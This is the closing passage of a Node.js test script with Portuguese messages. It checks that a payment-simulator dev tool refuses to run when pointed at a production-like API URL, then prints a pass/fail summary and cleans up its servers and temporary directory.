        const run = spawnSync(process.execPath, [path.join(BACKEND, 'dev', 'payment-simulator.js')], {
            cwd: SCRATCH, encoding: 'utf8', timeout: 20000,
            env: { ...process.env, NODE_ENV: 'development', ALPHAHUB_API_URL: 'https://alphahub-sub.online/api', MONGO_URI: 'mongodb://127.0.0.1:1/nao-conecta' },
        });
        ok(run.status === 1 && /DESLIGADO/.test(run.stderr), `saída ${run.status}: ${run.stderr}`);
    });

    // ---------- Resumo ----------
    const failed = results.filter((r) => r[0] !== 'OK');
    console.log(`\n${results.length - failed.length}/${results.length} testes passaram`);
    failed.forEach((f) => console.log(`  ✘ ${f[1]}: ${f[2]}`));
    server.close();
    gateway.close();
    await mongoose.disconnect();
    await rs.stop();
    process.chdir(os.tmpdir());
    fs.rmSync(SCRATCH, { recursive: true, force: true });
    process.exit(failed.length ? 1 : 0);
})().catch((error) => {
    console.error('Erro no teste:', error);
    process.exit(2);
});
